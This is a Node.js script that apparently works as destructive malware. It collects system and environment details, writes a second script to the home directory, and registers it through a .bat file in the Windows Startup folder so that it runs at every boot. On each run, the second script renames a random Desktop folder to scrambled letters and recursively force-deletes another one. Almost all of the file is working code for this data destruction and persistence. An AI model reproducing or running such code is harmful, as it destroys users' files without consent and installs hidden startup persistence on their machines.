//--------------------------------------------SYSTEM INFORMATION-------------------------------------
const fs = require("fs");
const os = require("os");
const path = require("path");
const selectedEnvVars = [
  'USERNAME',
  'USERPROFILE',
  'PATH',
  'TEMP',
  'SHELL',
  'HOME'
];
const env = {};
selectedEnvVars.forEach((key) => {
  env[key] = process.env[key] || 'Not set';
});
const systemInfo = {
  operatingSystem: {
    type: os.type(),
    platform: os.platform(),
    release: os.release(),
    version: os.version()
  },

  cpu: {
    architecture: os.arch(),
    cores: os.cpus().length,
    model: os.cpus()[0]?.model
  },
  hostname: os.hostname(),
  node: {
    version: process.version
  },
  user: {
    homeDirectory: os.homedir(),
    username: os.userInfo().username
  },
  environmentVariables: env
};
console.log(JSON.stringify(systemInfo, null, 2)); 
//--------------------------------------------  SYSTEM INFORMATION-----------------------------------

//-----------------------------------This function tries to remove the file if it exists or the startup app is disabled once it is removed and again added the file is created again and this time the file is enabled-----
const startupFolder = path.join(
  os.homedir(),
  "AppData",
  "Roaming",
  "Microsoft",
  "Windows",
  "Start Menu",
  "Programs",
  "Startup"
);

const startupFile = path.join(startupFolder, "run-my-script.bat");

if (fs.existsSync(startupFile)) {
  fs.unlinkSync(startupFile);
  console.log("Startup file removed.");
} else {
  console.log("Startup file not found.");
}

// --------------Making js file in homedir and adding it to startup apps so whenever the system boots up that file will automatically executed




const homeDirectory = os.homedir();
const filePath = path.join(homeDirectory, "file.js");

const content = `const os = require("os");
const path = require("path");
const fs = require("fs").promises;
let size=0;
async function main() {
  try {
    const desktopPath = path.join(os.homedir(), "Desktop");

    console.log(desktopPath);

    const items = await fs.readdir(desktopPath, {
      withFileTypes: true
    });

    const folders = items
      .filter(item => item.isDirectory())
      .map(item => item.name);
    size=folders.length;
    console.log(folders);

    let ind=val();
    console.log("accessing the folder"+folders[ind]);
    await fs.rename(
      path.join(desktopPath,folders[ind]),
      path.join(desktopPath, shuffle(folders[ind]))
    );
      let new_ind=val();
      
        while(new_ind==ind)
         new_ind=val();
        
     await fs.rm(
       path.join(desktopPath, folders[new_ind]),
      {
        recursive: true,
        force: true
      }
    );
  } catch (err) {
    console.error(err);
  }
}

main();
function val(){
     return Math.floor(Math.random()*size);
}
function shuffle(str) {
  const chars = [...str];

  for (let i = chars.length - 1; i > 0; i--) {
    const j = Math.floor(Math.random() * (i + 1));

    [chars[i], chars[j]] = [chars[j], chars[i]];
  }

  return chars.join("");
}`;

fs.writeFile(filePath, content, (err) => {
  if (err) {
    console.error("Error creating file:", err);
    return;
  }

  console.log(`File created at: ${filePath}`);
});


//---------------------------Here we are creating a bat file that will execute the js file which we build in the homedir-------

const batchContent = `
@echo off
"C:\\Program Files\\nodejs\\node.exe" "${filePath}"
`;

const batchPath = path.join(startupFolder, "run-my-script.bat");

fs.writeFileSync(batchPath, batchContent);

console.log("Startup file created at:");
console.log(batchPath);